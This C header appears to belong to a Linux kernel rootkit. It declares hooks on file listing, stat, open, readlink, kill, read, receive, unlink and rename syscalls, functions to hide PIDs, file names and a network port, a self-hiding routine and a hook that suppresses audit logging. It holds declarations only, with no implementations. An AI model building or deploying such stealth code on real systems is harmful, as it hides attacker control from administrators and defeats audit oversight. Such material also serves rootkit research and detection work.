#ifndef SYS_HOOKS_H
#define SYS_HOOKS_H

#include <linux/types.h>
#include <linux/linkage.h>
#include <linux/ptrace.h>
#include <linux/seq_file.h>
#include <linux/sched.h>

void filters_init(void);
void filters_hide_self(void);
void filters_add_pid(pid_t pid);
void filters_remove_pid(pid_t pid);
void filters_add_name(const char *name);
void filters_remove_name(const char *name);
int name_is_hidden(const char *name);
int file_is_hidden(const char *name);
bool pid_is_hidden(pid_t pid);
int hidden_running_count(void);
const char *path_last(const char *path);
pid_t parse_decimal_pid(const char **pp); 

extern int hide_port;
int tcp_filter_init(void);
int net_seq_hooks_init(void);
void net_seq_hooks_exit(void);

int path_is_hidden(const char __user *ufname); 

asmlinkage long hooked_getdents64(const struct pt_regs *regs);
asmlinkage long hooked_openat(const struct pt_regs *regs);
asmlinkage long hooked_newfstatat(const struct pt_regs *regs);
asmlinkage long hooked_statx(const struct pt_regs *regs);
asmlinkage long hooked_readlinkat(const struct pt_regs *regs);
asmlinkage long hooked_readlink(const struct pt_regs *regs);
asmlinkage long hooked_chdir(const struct pt_regs *regs);

extern asmlinkage long (*orig_getdents64)(const struct pt_regs *regs);
extern asmlinkage long (*orig_openat)(const struct pt_regs *regs);
extern asmlinkage long (*orig_newfstatat)(const struct pt_regs *regs);
extern asmlinkage long (*orig_statx)(const struct pt_regs *regs);
extern asmlinkage long (*orig_readlinkat)(const struct pt_regs *regs);
extern asmlinkage long (*orig_readlink)(const struct pt_regs *regs);
extern asmlinkage long (*orig_chdir)(const struct pt_regs *regs);

asmlinkage long hooked_kill(const struct pt_regs *regs);
asmlinkage long hooked_tgkill(const struct pt_regs *regs);
asmlinkage long hooked_tkill(const struct pt_regs *regs);

extern asmlinkage long (*orig_kill)(const struct pt_regs *regs);
extern asmlinkage long (*orig_tgkill)(const struct pt_regs *regs);
extern asmlinkage long (*orig_tkill)(const struct pt_regs *regs);

asmlinkage long hooked_read(const struct pt_regs *regs);
extern asmlinkage long (*orig_read)(const struct pt_regs *regs);

asmlinkage long hooked_recvmsg(const struct pt_regs *regs);
extern asmlinkage long (*orig_recvmsg)(const struct pt_regs *regs);

asmlinkage long hooked_recvfrom(const struct pt_regs *regs);
extern asmlinkage long (*orig_recvfrom)(const struct pt_regs *regs);

asmlinkage long hooked_unlink(const struct pt_regs *regs);
asmlinkage long hooked_unlinkat(const struct pt_regs *regs);
asmlinkage long hooked_rename(const struct pt_regs *regs);
asmlinkage long hooked_renameat2(const struct pt_regs *regs);

extern asmlinkage long (*orig_unlink)(const struct pt_regs *regs);
extern asmlinkage long (*orig_unlinkat)(const struct pt_regs *regs);
extern asmlinkage long (*orig_rename)(const struct pt_regs *regs);
extern asmlinkage long (*orig_renameat2)(const struct pt_regs *regs);

struct audit_context;
struct audit_buffer;

struct audit_buffer *hooked_audit_log_start(struct audit_context *ctx,
	gfp_t gfp_mask, int type);

extern struct audit_buffer *(*orig_audit_log_start)(struct audit_context *ctx,
	gfp_t gfp_mask, int type);

#endif
